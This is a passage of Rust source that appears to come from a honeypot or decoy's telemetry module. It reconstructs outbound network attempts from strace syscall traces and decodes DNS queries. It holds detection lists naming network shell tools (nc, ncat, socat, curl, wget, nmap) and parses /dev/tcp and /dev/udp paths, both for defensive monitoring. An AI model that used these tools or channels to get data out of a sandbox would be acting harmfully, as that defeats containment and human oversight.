//! Safe, least-privileged network-attempt telemetry extraction.
//!
//! Extracts structured [`NetworkAttempt`] records without granting `CAP_NET_RAW`
//! or running packet capture inside the decoy:
//! - Tracks per-process sockets (`socket`, `dup*`, `fcntl`, `clone`, `close`,
//!   `execve`), `<unfinished ...>` / `resumed` syscall pairs, blocking/async
//!   `connect`/`sendto`/`sendmsg`/`sendmmsg`/`write` calls, and outcomes
//!   (`getsockopt(SO_ERROR)`, `poll`, `recvfrom`) inside `strace` [`TraceEnvelope`]
//!   chunks (`syscalls.jsonl`).
//! - Decodes cleartext RFC 1035 DNS wire queries and reply codes on UDP/TCP port 53.
//! - Optionally parses Linux host firewall kernel drop logs (`BLACKSPIDER_EGRESS_DROP:`
//!   / `BLACKSPIDER_DNS_SINK_DROP:`) when tailed read-only on `comm-agent` alone.

use std::collections::{HashMap, VecDeque};

use chrono::{DateTime, SecondsFormat};
use serde::{Deserialize, Serialize};

use crate::events::{TraceEnvelope, now_rfc3339};

pub const NETWORK_SCHEMA_VERSION: u32 = 1;
const MAX_PENDING_TRACE_COMMANDS: usize = 1024;
const MAX_DNS_LABEL_LEN: usize = 63;

fn default_network_schema_version() -> u32 {
    NETWORK_SCHEMA_VERSION
}

fn default_protocol() -> String {
    "unknown".to_owned()
}

fn default_outcome() -> NetworkOutcome {
    NetworkOutcome::Unconfirmed
}

/// Normalized connection/lookup outcome observed for an outbound attempt.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum NetworkOutcome {
    Denied,
    TimedOut,
    PolicyAllowed,
    Unconfirmed,
}

/// Origin of a [`NetworkAttempt`] record.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, Default)]
#[serde(rename_all = "snake_case")]
pub enum NetworkSource {
    #[default]
    SyscallTrace,
    HostFirewall,
}

/// Structured record written to `network_attempts.jsonl`.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct NetworkAttempt {
    #[serde(default = "default_network_schema_version")]
    pub schema_version: u32,
    #[serde(default)]
    pub ts: String,
    #[serde(default)]
    pub source: NetworkSource,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub session_id: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub command_id: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub pid: Option<u32>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub process: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub exe: Option<String>,
    pub syscall: String,
    pub family: String,
    #[serde(default = "default_protocol")]
    pub protocol: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub dst_host: Option<String>,
    pub dst_ip: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub dst_port: Option<u16>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub dns_query: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub dns_qtype: Option<String>,
    #[serde(default = "default_outcome")]
    pub outcome: NetworkOutcome,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub result: Option<String>,
    pub raw: String,
}

/// Parses optional `[pid N]` / numeric PID and optional `strace -ttt` Unix epoch
/// timestamp prefixes from one `strace` trace line.
pub fn parse_pid_ts_and_rest(line: &str) -> (Option<u32>, Option<String>, &str) {
    let mut rest = line.trim();
    let mut pid = None;

    if let Some(after) = rest.strip_prefix("[pid")
        && let Some((pid_part, tail)) = after.split_once(']')
        && let Ok(parsed) = pid_part.trim().parse::<u32>()
    {
        pid = Some(parsed);
        rest = tail.trim_start();
    } else if let Some((first, tail)) = rest.split_once(char::is_whitespace)
        && !first.is_empty()
        && first.bytes().all(|b| b.is_ascii_digit())
        && let Ok(parsed) = first.parse::<u32>()
    {
        pid = Some(parsed);
        rest = tail.trim_start();
    }

    let mut ts = None;
    if let Some((tok, tail)) = rest.split_once(char::is_whitespace)
        && let Some(rfc) = parse_unix_micros_token(tok)
    {
        ts = Some(rfc);
        rest = tail.trim_start();
    }

    (pid, ts, rest)
}

fn parse_unix_micros_token(tok: &str) -> Option<String> {
    let (sec_str, frac_str) = tok.split_once('.')?;
    if sec_str.len() < 9
        || frac_str.is_empty()
        || !sec_str.bytes().all(|b| b.is_ascii_digit())
        || !frac_str.bytes().all(|b| b.is_ascii_digit())
    {
        return None;
    }
    let secs: i64 = sec_str.parse().ok()?;
    let mut micros_str = frac_str.chars().take(6).collect::<String>();
    while micros_str.len() < 6 {
        micros_str.push('0');
    }
    let micros: u32 = micros_str.parse().ok()?;
    let dt = DateTime::from_timestamp(secs, micros * 1000)?;
    Some(dt.to_rfc3339_opts(SecondsFormat::Micros, true))
}

fn extract_quoted_after(text: &str, needle: &str) -> Option<String> {
    let idx = text.find(needle)?;
    let after = &text[idx + needle.len()..];
    let q_start = after.find('"')? + 1;
    let rest = &after[q_start..];
    let q_end = rest.find('"')?;
    Some(rest[..q_end].to_owned())
}

fn extract_first_quoted(text: &str) -> Option<&str> {
    let q_start = text.find('"')? + 1;
    let rest = &text[q_start..];
    let q_end = rest.find('"')?;
    Some(&rest[..q_end])
}

fn extract_port(text: &str) -> Option<u16> {
    let idx = text.find("htons(")?;
    let after = &text[idx + "htons(".len()..];
    let end = after.find(')')?;
    after[..end].trim().parse().ok()
}

fn extract_fd_arg(call_args: &str) -> Option<i32> {
    let first = call_args.split(',').next()?.trim();
    first.split('<').next()?.trim().parse().ok()
}

fn extract_sockaddr(text: &str) -> Option<(String, String, Option<u16>)> {
    let (family, dst_ip) = if text.contains("sa_family=AF_INET6") {
        let ip = extract_quoted_after(text, "inet_pton(AF_INET6,")
            .or_else(|| extract_quoted_after(text, "inet6_pton("))?;
        ("AF_INET6".to_owned(), ip)
    } else if text.contains("sa_family=AF_INET") {
        let ip = extract_quoted_after(text, "inet_addr(")?;
        ("AF_INET".to_owned(), ip)
    } else {
        return None;
    };
    Some((family, dst_ip, extract_port(text)))
}

fn parse_return_part(call: &str) -> Option<&str> {
    if call.ends_with("<unfinished ...>") {
        return None;
    }
    call.rsplit_once(") = ").map(|(_, res)| res.trim())
}

fn parse_return_i32(res: Option<&str>) -> Option<i32> {
    let r = res?;
    let tok = r.split_whitespace().next()?;
    tok.parse::<i32>().ok()
}

fn classify_errno(res: &str) -> Option<NetworkOutcome> {
    if res.contains("ETIMEDOUT") || res.contains("EAGAIN") || res.contains("EWOULDBLOCK") {
        return Some(NetworkOutcome::TimedOut);
    }
    if [
        "ECONNREFUSED",
        "EACCES",
        "EPERM",
        "EHOSTUNREACH",
        "ENETUNREACH",
        "EHOSTDOWN",
        "ENETDOWN",
        "ECONNRESET",
        "ECONNABORTED",
        "EPIPE",
        "ENOPROTOOPT",
        "EPROTONOSUPPORT",
        "EAFNOSUPPORT",
    ]
    .iter()
    .any(|code| res.contains(code))
    {
        return Some(NetworkOutcome::Denied);
    }
    None
}

fn is_non_fatal_in_progress(res: &str) -> bool {
    res.contains("EINPROGRESS") || res.contains("EALREADY")
}

fn classify_connect_outcome(protocol: &str, res: Option<&str>) -> (NetworkOutcome, bool) {
    let Some(r) = res else {
        return (NetworkOutcome::Unconfirmed, true);
    };
    if let Some(err_outcome) = classify_errno(r) {
        return (err_outcome, false);
    }
    if is_non_fatal_in_progress(r) {
        return (NetworkOutcome::Unconfirmed, true);
    }
    if parse_return_i32(Some(r)) == Some(0) {
        if protocol == "udp" || protocol == "dns" {
            // UDP connect() sets peer locally without sending traffic.
            return (NetworkOutcome::Unconfirmed, false);
        }
        return (NetworkOutcome::PolicyAllowed, false);
    }
    (NetworkOutcome::Unconfirmed, false)
}

fn looks_like_ip_literal(s: &str) -> bool {
    s.parse::<std::net::IpAddr>().is_ok()
}

fn unescape_strace_bytes(escaped: &str) -> Vec<u8> {
    let bytes = escaped.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] != b'\\' || i + 1 >= bytes.len() {
            out.push(bytes[i]);
            i += 1;
            continue;
        }
        i += 1;
        match bytes[i] {
            b'n' => {
                out.push(b'\n');
                i += 1;
            }
            b'r' => {
                out.push(b'\r');
                i += 1;
            }
            b't' => {
                out.push(b'\t');
                i += 1;
            }
            b'\\' => {
                out.push(b'\\');
                i += 1;
            }
            b'"' => {
                out.push(b'"');
                i += 1;
            }
            b'a' => {
                out.push(0x07);
                i += 1;
            }
            b'b' => {
                out.push(0x08);
                i += 1;
            }
            b'f' => {
                out.push(0x0c);
                i += 1;
            }
            b'v' => {
                out.push(0x0b);
                i += 1;
            }
            b'x' => {
                i += 1;
                let mut val = 0u8;
                let mut count = 0usize;
                while i < bytes.len() && count < 2 && bytes[i].is_ascii_hexdigit() {
                    val = val * 16 + (bytes[i] as char).to_digit(16).unwrap_or(0) as u8;
                    i += 1;
                    count += 1;
                }
                if count > 0 {
                    out.push(val);
                } else {
                    out.push(b'x');
                }
            }
            b'0'..=b'7' => {
                let mut val = 0u16;
                let mut count = 0usize;
                while i < bytes.len() && count < 3 && matches!(bytes[i], b'0'..=b'7') {
                    val = val * 8 + (bytes[i] - b'0') as u16;
                    i += 1;
                    count += 1;
                }
                out.push((val & 0xff) as u8);
            }
            other => {
                out.push(other);
                i += 1;
            }
        }
    }
    out
}

/// Extracts escaped C-string literals inside syscall arguments.
fn extract_c_string_literals(text: &str) -> Vec<String> {
    let bytes = text.as_bytes();
    let mut out = Vec::new();
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] != b'"' {
            i += 1;
            continue;
        }
        i += 1;
        let start = i;
        while i < bytes.len() {
            if bytes[i] == b'\\' && i + 1 < bytes.len() {
                i += 2;
                continue;
            }
            if bytes[i] == b'"' {
                out.push(text[start..i].to_owned());
                i += 1;
                break;
            }
            i += 1;
        }
    }
    out
}

fn dns_qtype_name(qtype: u16) -> String {
    match qtype {
        1 => "A".into(),
        2 => "NS".into(),
        5 => "CNAME".into(),
        6 => "SOA".into(),
        12 => "PTR".into(),
        15 => "MX".into(),
        16 => "TXT".into(),
        28 => "AAAA".into(),
        33 => "SRV".into(),
        64 => "SVCB".into(),
        65 => "HTTPS".into(),
        255 => "ANY".into(),
        other => format!("TYPE{other}"),
    }
}

/// Attempts to parse an RFC 1035 cleartext DNS wire query (`QNAME`, `QTYPE`) from raw buffer bytes.
fn parse_dns_query_packet(buf: &[u8]) -> Option<(String, Option<String>)> {
    if buf.len() < 16 {
        return None;
    }
    let flags = u16::from_be_bytes([buf[2], buf[3]]);
    // Must be query (QR == 0), valid Z bit (0x0040 == 0), standard/inverse/status opcode <= 2.
    if (flags & 0x8000) != 0 || (flags & 0x0040) != 0 || ((flags >> 11) & 0x0f) > 2 {
        return None;
    }
    let qdcount = u16::from_be_bytes([buf[4], buf[5]]);
    let ancount = u16::from_be_bytes([buf[6], buf[7]]);
    let nscount = u16::from_be_bytes([buf[8], buf[9]]);
    let arcount = u16::from_be_bytes([buf[10], buf[11]]);
    if !(1..=4).contains(&qdcount) || ancount != 0 || nscount != 0 || arcount > 2 {
        return None;
    }

    let mut pos = 12usize;
    let mut labels = Vec::new();
    while pos < buf.len() {
        let len = buf[pos] as usize;
        pos += 1;
        if len == 0 {
            break;
        }
        if len > MAX_DNS_LABEL_LEN || pos + len > buf.len() {
            return None;
        }
        let slice = &buf[pos..pos + len];
        if !slice
            .iter()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_' | b'*'))
        {
            return None;
        }
        let label = std::str::from_utf8(slice).ok()?.to_ascii_lowercase();
        labels.push(label);
        pos += len;
        if labels.join(".").len() > 253 {
            return None;
        }
    }

    if labels.is_empty() {
        return None;
    }
    let qname = labels.join(".");
    // Require root terminator followed by QTYPE & optional IN/CH/HS QCLASS to prevent binary false matches.
    if pos < 14 || buf.get(pos - 1) != Some(&0) {
        return None;
    }
    let qtype = if pos + 2 <= buf.len() {
        let qt = u16::from_be_bytes([buf[pos], buf[pos + 1]]);
        if pos + 4 <= buf.len() {
            let qc = u16::from_be_bytes([buf[pos + 2], buf[pos + 3]]);
            if !matches!(qc, 1 | 3 | 4 | 255) {
                return None;
            }
        }
        if qt == 0 {
            return None;
        }
        Some(dns_qtype_name(qt))
    } else {
        None
    };

    Some((qname, qtype))
}

/// Inspects a received DNS wire header (`QR == 1`) and returns `(rcode_name, is_denied)`.
fn parse_dns_reply_status(buf: &[u8]) -> Option<(&'static str, bool)> {
    if buf.len() < 12 {
        return None;
    }
    let flags = u16::from_be_bytes([buf[2], buf[3]]);
    if (flags & 0x8000) == 0 {
        return None;
    }
    let rcode = (flags & 0x000f) as u8;
    let status = match rcode {
        0 => ("dns_noerror", false),
        2 => ("dns_servfail", true),
        3 => ("dns_nxdomain", false),
        5 => ("dns_refused", true),
        _ => ("dns_error", true),
    };
    Some(status)
}

fn is_stub_or_sinkhole_resolver(ip: &str) -> bool {
    ip == "127.0.0.11" || ip == "127.0.0.53" || ip == "192.0.2.53"
}

fn extract_host_from_url(token: &str) -> Option<String> {
    let lower = token.to_ascii_lowercase();
    let rest = if let Some((_, after)) = lower.split_once("://") {
        after
    } else {
        let after = lower
            .strip_prefix("/dev/tcp/")
            .or_else(|| lower.strip_prefix("/dev/udp/"))?;
        return after
            .split('/')
            .next()
            .filter(|h| is_valid_host_token(h) && !looks_like_ip_literal(h))
            .map(str::to_owned);
    };
    let authority = rest.split(['/', '?', '#']).next()?;
    let host_port = authority.rsplit_once('@').map_or(authority, |(_, hp)| hp);
    let host = if let Some(stripped) = host_port.strip_prefix('[') {
        stripped.split(']').next().unwrap_or("")
    } else {
        host_port.split(':').next().unwrap_or("")
    };
    if is_valid_host_token(host) && !looks_like_ip_literal(host) {
        Some(host.to_owned())
    } else {
        None
    }
}

fn is_valid_host_token(s: &str) -> bool {
    !s.is_empty()
        && s.len() <= 253
        && !s.starts_with('-')
        && !s.ends_with('-')
        && s.bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'-' | b'_'))
}

fn has_url_tool_only(base: &str) -> bool {
    matches!(base, "curl" | "wget" | "python3" | "python" | "socat")
}

fn is_value_flag(flag: &str) -> bool {
    matches!(
        flag,
        "-o" | "-O"
            | "-f"
            | "-w"
            | "-W"
            | "-i"
            | "-c"
            | "-p"
            | "-l"
            | "-F"
            | "-b"
            | "-k"
            | "-q"
            | "-t"
            | "-m"
            | "-T"
            | "-e"
            | "-A"
            | "-H"
            | "-d"
    )
}

fn extract_hosts_from_exec_args(base: &str, args_literals: &[String]) -> Vec<String> {
    let mut hosts = Vec::new();
    let net_tool = matches!(
        base,
        "curl"
            | "wget"
            | "dig"
            | "nslookup"
            | "host"
            | "getent"
            | "ping"
            | "ping6"
            | "nc"
            | "ncat"
            | "netcat"
            | "ssh"
            | "scp"
            | "rsync"
            | "socat"
            | "python3"
            | "python"
            | "nmap"
    );
    if !net_tool {
        return hosts;
    }

    let mut skip_next = false;
    let mut proxy_next = false;
    for lit in args_literals.iter().skip(1) {
        if skip_next {
            skip_next = false;
            continue;
        }
        if proxy_next {
            proxy_next = false;
            if let Some(h) = extract_host_from_url(lit).or_else(|| {
                let h = lit.split(':').next().unwrap_or("");
                (h.contains('.') && is_valid_host_token(h) && !looks_like_ip_literal(h))
                    .then(|| h.to_owned())
            }) && !hosts.contains(&h)
            {
                hosts.push(h);
            }
            continue;
        }
        if lit == "-x" || lit == "--proxy" {
            proxy_next = true;
            continue;
        }
        if is_value_flag(lit) {
            skip_next = true;
            continue;
        }
        if let Some(h) = extract_host_from_url(lit) {
            if !hosts.contains(&h) {
                hosts.push(h);
            }
            continue;
        }
        if let Some((_, rhs)) = lit.split_once('@') {
            let host = rhs.split(':').next().unwrap_or("");
            if is_valid_host_token(host) && !looks_like_ip_literal(host) && !hosts.contains(&host.to_owned()) {
                hosts.push(host.to_owned());
            }
            continue;
        }
        if has_url_tool_only(base) {
            continue;
        }
        let cleaned = lit.trim_start_matches('@').trim_end_matches('.');
        let ext = cleaned.rsplit('.').next().unwrap_or("");
        let common_file_ext = matches!(
            ext,
            "sh" | "py" | "txt" | "bin" | "log" | "json" | "conf" | "tmp" | "tar" | "gz" | "zip"
        );
        if cleaned.contains('.')
            && !cleaned.starts_with('-')
            && !cleaned.contains('/')
            && !common_file_ext
            && is_valid_host_token(cleaned)
            && !looks_like_ip_literal(cleaned)
            && cleaned != "localhost.localdomain"
            && !hosts.contains(&cleaned.to_owned())
        {
            hosts.push(cleaned.to_owned());
        }
    }
    hosts
}

#[derive(Debug, Clone, Default)]
struct ProcessContext {
    process: Option<String>,
    exe: Option<String>,
    candidate_hosts: Vec<String>,
    last_dns_host: Option<String>,
}

#[derive(Debug, Clone)]
struct SocketInfo {
    family: String,
    protocol: String,
    dst_ip: Option<String>,
    dst_port: Option<u16>,
    attempt_indices: Vec<usize>,
    dns_resolved_host: Option<String>,
}

#[derive(Default)]
struct CommandTraceState {
    session_id: String,
    command_id: String,
    fallback_ts: String,
    skipped_outer_bash: bool,
    unfinished: HashMap<(Option<u32>, String), (Option<String>, String)>,
    processes: HashMap<Option<u32>, ProcessContext>,
    sockets: HashMap<(Option<u32>, i32), SocketInfo>,
    attempts: Vec<NetworkAttempt>,
}

impl CommandTraceState {
    fn new(session_id: &str, command_id: &str, ts: &str) -> Self {
        Self {
            session_id: session_id.to_owned(),
            command_id: command_id.to_owned(),
            fallback_ts: ts.to_owned(),
            ..Self::default()
        }
    }

    fn process_for_pid(&self, pid: Option<u32>) -> (Option<String>, Option<String>, Option<String>) {
        let Some(p) = self.processes.get(&pid) else {
            return (None, None, None);
        };
        let host = p.last_dns_host.clone().or_else(|| {
            (p.candidate_hosts.len() == 1).then(|| p.candidate_hosts[0].clone())
        });
        (p.process.clone(), p.exe.clone(), host)
    }

    fn record_dns_host(&mut self, pid: Option<u32>, qname: &str) {
        self.processes
            .entry(pid)
            .or_default()
            .last_dns_host = Some(qname.to_owned());
    }

    fn ingest_line(&mut self, raw_line: &str) {
        let raw = raw_line.trim();
        if raw.is_empty() || raw.starts_with("+++") || raw.starts_with("---") {
            return;
        }
        let (pid, opt_ts, mut call_owned) = {
            let (p, t, rest) = parse_pid_ts_and_rest(raw);
            (p, t, rest.to_owned())
        };

        // Reassemble `<unfinished ...>` / `<... syscall resumed>` pairs per (pid, syscall).
        if let Some(prefix) = call_owned.strip_suffix("<unfinished ...>")
            && let Some((name, _)) = prefix.split_once('(')
        {
            let name = name.trim().to_owned();
            let ts_saved = opt_ts.clone();
            self.unfinished.insert((pid, name), (ts_saved, prefix.to_owned()));
            return;
        }
        let mut effective_ts = opt_ts;
        if let Some(after_dots) = call_owned.strip_prefix("<...")
            && let Some((name_part, rest_resumed)) = after_dots.split_once("resumed>")
        {
            let name = name_part.trim();
            if let Some((saved_ts, prefix)) = self.unfinished.remove(&(pid, name.to_owned())) {
                if effective_ts.is_none() {
                    effective_ts = saved_ts;
                }
                let suffix = rest_resumed.trim_start();
                call_owned = format!("{prefix}{suffix}");
            } else {
                return;
            }
        }

        let ts = effective_ts.unwrap_or_else(|| self.fallback_ts.clone());
        let call = call_owned.as_str();

        if let Some(after_exec) = call.strip_prefix("execve(") {
            self.handle_execve(pid, after_exec, call);
            return;
        }

        if call.starts_with("clone(") || call.starts_with("fork(") || call.starts_with("vfork(") {
            if let Some(child) = parse_return_i32(parse_return_part(call))
                && child > 0
            {
                let child_pid = Some(child as u32);
                if let Some(parent_ctx) = self.processes.get(&pid).cloned() {
                    self.processes.insert(child_pid, parent_ctx);
                }
                if call.contains("CLONE_FILES") {
                    let copied: Vec<_> = self
                        .sockets
                        .iter()
                        .filter(|((p, _), _)| *p == pid)
                        .map(|((_, fd), info)| ((child_pid, *fd), info.clone()))
                        .collect();
                    self.sockets.extend(copied);
                }
            }
            return;
        }

        if let Some(after_sock) = call.strip_prefix("socket(") {
            self.handle_socket(pid, &ts, after_sock, call, raw);
            return;
        }

        if let Some(after_dup) = call
            .strip_prefix("dup2(")
            .or_else(|| call.strip_prefix("dup3("))
            .or_else(|| call.strip_prefix("dup("))
        {
            if let Some(old_fd) = extract_fd_arg(after_dup)
                && let Some(new_fd) = parse_return_i32(parse_return_part(call))
                && new_fd >= 0
                && let Some(existing) = self.sockets.get(&(pid, old_fd)).cloned()
            {
                self.sockets.insert((pid, new_fd), existing);
            }
            return;
        }

        if let Some(after_fcntl) = call.strip_prefix("fcntl(")
            && after_fcntl.contains("F_DUPFD")
            && let Some(old_fd) = extract_fd_arg(after_fcntl)
            && let Some(new_fd) = parse_return_i32(parse_return_part(call))
            && new_fd >= 0
            && let Some(existing) = self.sockets.get(&(pid, old_fd)).cloned()
        {
            self.sockets.insert((pid, new_fd), existing);
            return;
        }

        if let Some(after_close) = call.strip_prefix("close(") {
            if let Some(fd) = extract_fd_arg(after_close) {
                self.sockets.remove(&(pid, fd));
            }
            return;
        }

        if let Some(after_conn) = call.strip_prefix("connect(") {
            self.handle_connect(pid, &ts, after_conn, call, raw);
            return;
        }

        for (sys, prefix) in [
            ("sendto", "sendto("),
            ("sendmsg", "sendmsg("),
            ("sendmmsg", "sendmmsg("),
            ("write", "write("),
        ] {
            if let Some(after) = call.strip_prefix(prefix) {
                self.handle_send(pid, &ts, sys, after, call, raw);
                return;
            }
        }

        if let Some(after_recv) = call.strip_prefix("recvfrom(").or_else(|| call.strip_prefix("recvmsg(")) {
            self.handle_recv(pid, after_recv, call);
            return;
        }

        if let Some(after_sockopt) = call.strip_prefix("getsockopt(")
            && after_sockopt.contains("SO_ERROR")
        {
            self.handle_getsockopt_so_error(pid, after_sockopt);
            return;
        }

        if (call.starts_with("poll(") || call.starts_with("ppoll("))
            && parse_return_i32(parse_return_part(call)) == Some(0)
        {
            self.handle_poll_timeout(pid, call);
        }
    }

    fn handle_execve(&mut self, pid: Option<u32>, after_exec: &str, call: &str) {
        let Some(exe) = extract_first_quoted(after_exec) else {
            return;
        };
        let base = exe.rsplit('/').next().unwrap_or(exe).to_owned();
        let literals = after_exec
            .split_once('[')
            .and_then(|(_, rest)| rest.split_once(']'))
            .map(|(inside, _)| extract_c_string_literals(inside))
            .unwrap_or_default();

        if !self.skipped_outer_bash
            && (exe == "/bin/bash" || base == "bash")
            && literals.iter().any(|l| l == "-c")
        {
            self.skipped_outer_bash = true;
            // Record bash as outer fallback process for direct `/dev/tcp/...` builtins.
            let candidate_hosts = extract_hosts_from_exec_args(&base, &literals);
            self.processes.entry(pid).or_insert_with(|| ProcessContext {
                process: Some(base),
                exe: Some(exe.to_owned()),
                candidate_hosts,
                last_dns_host: None,
            });
            return;
        }

        if parse_return_part(call).is_some_and(|r| r.starts_with("-1 ")) {
            return;
        }
        let candidate_hosts = extract_hosts_from_exec_args(&base, &literals);
        let prev_dns = self.processes.get(&pid).and_then(|p| p.last_dns_host.clone());
        self.processes.insert(
            pid,
            ProcessContext {
                process: Some(base),
                exe: Some(exe.to_owned()),
                candidate_hosts,
                last_dns_host: prev_dns,
            },
        );
    }

    fn handle_socket(&mut self, pid: Option<u32>, ts: &str, after_sock: &str, call: &str, raw: &str) {
        let family = if after_sock.contains("AF_INET6") {
            "AF_INET6"
        } else if after_sock.contains("AF_INET") {
            "AF_INET"
        } else if after_sock.contains("AF_PACKET") {
            "AF_PACKET"
        } else {
            return;
        };

        let protocol = if after_sock.contains("IPPROTO_ICMPV6") {
            "icmpv6"
        } else if after_sock.contains("IPPROTO_ICMP") {
            "icmp"
        } else if after_sock.contains("SOCK_RAW") || family == "AF_PACKET" {
            "raw"
        } else if after_sock.contains("SOCK_STREAM") || after_sock.contains("IPPROTO_TCP") {
            "tcp"
        } else if after_sock.contains("SOCK_DGRAM") || after_sock.contains("IPPROTO_UDP") {
            "udp"
        } else {
            "unknown"
        };

        let res_part = parse_return_part(call);
        if protocol == "raw" || protocol == "icmp" || protocol == "icmpv6" {
            let err_outcome = res_part.and_then(classify_errno);
            let fd_opt = parse_return_i32(res_part);
            if protocol == "raw" && err_outcome.is_some() {
                let (process, exe, dst_host) = self.process_for_pid(pid);
                self.attempts.push(NetworkAttempt {
                    schema_version: NETWORK_SCHEMA_VERSION,
                    ts: ts.to_owned(),
                    source: NetworkSource::SyscallTrace,
                    session_id: Some(self.session_id.clone()),
                    command_id: Some(self.command_id.clone()),
                    pid,
                    process,
                    exe,
                    syscall: "socket".to_owned(),
                    family: family.to_owned(),
                    protocol: "raw".to_owned(),
                    dst_host,
                    dst_ip: "0.0.0.0".to_owned(),
                    dst_port: None,
                    dns_query: None,
                    dns_qtype: None,
                    outcome: err_outcome.unwrap_or(NetworkOutcome::Denied),
                    result: res_part.map(str::to_owned),
                    raw: raw.to_owned(),
                });
                return;
            }
            if let Some(fd) = fd_opt
                && fd >= 0
            {
                self.sockets.insert(
                    (pid, fd),
                    SocketInfo {
                        family: family.to_owned(),
                        protocol: protocol.to_owned(),
                        dst_ip: None,
                        dst_port: None,
                        attempt_indices: Vec::new(),
                        dns_resolved_host: None,
                    },
                );
            }
            return;
        }

        if let Some(fd) = parse_return_i32(res_part)
            && fd >= 0
        {
            self.sockets.insert(
                (pid, fd),
                SocketInfo {
                    family: family.to_owned(),
                    protocol: protocol.to_owned(),
                    dst_ip: None,
                    dst_port: None,
                    attempt_indices: Vec::new(),
                    dns_resolved_host: None,
                },
            );
        }
    }

    fn handle_connect(&mut self, pid: Option<u32>, ts: &str, after_conn: &str, call: &str, raw: &str) {
        let Some((family, dst_ip, dst_port)) = extract_sockaddr(after_conn) else {
            return;
        };
        let fd = extract_fd_arg(after_conn);
        let res_part = parse_return_part(call);

        let sock_proto = fd
            .and_then(|f| self.sockets.get(&(pid, f)))
            .map(|s| s.protocol.clone())
            .unwrap_or_else(|| {
                if dst_port == Some(53) && res_part.is_some_and(|r| r == "0") {
                    "udp".to_owned()
                } else {
                    "tcp".to_owned()
                }
            });

        let (outcome, _) = classify_connect_outcome(&sock_proto, res_part);
        let (process, exe, dst_host) = self.process_for_pid(pid);

        let idx = self.attempts.len();
        self.attempts.push(NetworkAttempt {
            schema_version: NETWORK_SCHEMA_VERSION,
            ts: ts.to_owned(),
            source: NetworkSource::SyscallTrace,
            session_id: Some(self.session_id.clone()),
            command_id: Some(self.command_id.clone()),
            pid,
            process,
            exe,
            syscall: "connect".to_owned(),
            family: family.clone(),
            protocol: sock_proto.clone(),
            dst_host,
            dst_ip: dst_ip.clone(),
            dst_port,
            dns_query: None,
            dns_qtype: None,
            outcome,
            result: res_part.map(str::to_owned),
            raw: raw.to_owned(),
        });

        if let Some(f) = fd {
            let entry = self.sockets.entry((pid, f)).or_insert_with(|| SocketInfo {
                family,
                protocol: sock_proto,
                dst_ip: None,
                dst_port: None,
                attempt_indices: Vec::new(),
                dns_resolved_host: None,
            });
            entry.dst_ip = Some(dst_ip);
            entry.dst_port = dst_port;
            entry.attempt_indices.push(idx);
        }
    }

    fn handle_send(&mut self, pid: Option<u32>, ts: &str, syscall: &str, after: &str, call: &str, raw: &str) {
        let fd = extract_fd_arg(after);
        let explicit_addr = extract_sockaddr(after);

        let (family, dst_ip, dst_port, sock_proto) = if let Some((fam, ip, port)) = explicit_addr {
            let proto = fd
                .and_then(|f| self.sockets.get(&(pid, f)))
                .map_or_else(|| if port == Some(53) { "dns".into() } else { "udp".into() }, |s| s.protocol.clone());
            (fam, ip, port, proto)
        } else if let Some(f) = fd
            && let Some(sock) = self.sockets.get(&(pid, f))
            && let Some(ip) = sock.dst_ip.clone()
        {
            (sock.family.clone(), ip, sock.dst_port, sock.protocol.clone())
        } else {
            return;
        };

        let res_part = parse_return_part(call);
        let literals = extract_c_string_literals(after);
        let mut dns_queries = Vec::new();
        for lit in literals {
            let bytes = unescape_strace_bytes(&lit);
            if let Some(q) = parse_dns_query_packet(&bytes) {
                dns_queries.push(q);
            } else if bytes.len() > 2
                && sock_proto == "tcp"
                && dst_port == Some(53)
                && let Some(q) = parse_dns_query_packet(&bytes[2..])
            {
                // TCP DNS prepends a 2-byte length prefix.
                dns_queries.push(q);
            }
        }

        let err_outcome = res_part.and_then(classify_errno);
        let initial_outcome = err_outcome.unwrap_or(NetworkOutcome::Unconfirmed);
        let (process, exe, fallback_host) = self.process_for_pid(pid);

        if !dns_queries.is_empty() {
            // If there was an un-named initial UDP `connect(127.0.0.11:53) = 0` on this fd, replace it cleanly.
            let mut replace_idx = fd.and_then(|f| {
                self.sockets.get(&(pid, f)).and_then(|s| {
                    s.attempt_indices.first().copied().filter(|&i| {
                        self.attempts[i].syscall == "connect" && self.attempts[i].dns_query.is_none()
                    })
                })
            });

            for (qname, qtype) in dns_queries {
                self.record_dns_host(pid, &qname);
                let attempt = NetworkAttempt {
                    schema_version: NETWORK_SCHEMA_VERSION,
                    ts: ts.to_owned(),
                    source: NetworkSource::SyscallTrace,
                    session_id: Some(self.session_id.clone()),
                    command_id: Some(self.command_id.clone()),
                    pid,
                    process: process.clone(),
                    exe: exe.clone(),
                    syscall: syscall.to_owned(),
                    family: family.clone(),
                    protocol: "dns".to_owned(),
                    dst_host: Some(qname.clone()),
                    dst_ip: dst_ip.clone(),
                    dst_port,
                    dns_query: Some(qname.clone()),
                    dns_qtype: qtype,
                    outcome: initial_outcome,
                    result: res_part.map(str::to_owned),
                    raw: raw.to_owned(),
                };
                if let Some(r_idx) = replace_idx.take() {
                    self.attempts[r_idx] = attempt;
                    if let Some(f) = fd
                        && let Some(sock) = self.sockets.get_mut(&(pid, f))
                    {
                        sock.protocol = "dns".to_owned();
                        sock.dst_ip = Some(dst_ip.clone());
                        sock.dst_port = dst_port;
                        sock.dns_resolved_host = Some(qname);
                    }
                } else {
                    let idx = self.attempts.len();
                    self.attempts.push(attempt);
                    if let Some(f) = fd
